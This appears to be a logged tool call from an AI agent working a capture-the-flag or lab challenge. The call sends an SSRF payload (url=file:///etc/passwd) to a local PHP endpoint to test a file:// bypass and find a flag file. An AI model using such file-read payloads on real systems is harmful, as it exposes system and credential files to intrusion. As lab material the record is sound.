# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 回显 /etc/passwd 内容则 file:// 绕过成立并定位 flag 文件，否则换变体","directly_call_identifier":"ssrf_file_wrapper_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=file:///etc/passwd","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"ssrf_probe_validation_process","op":"doing"}]}
```

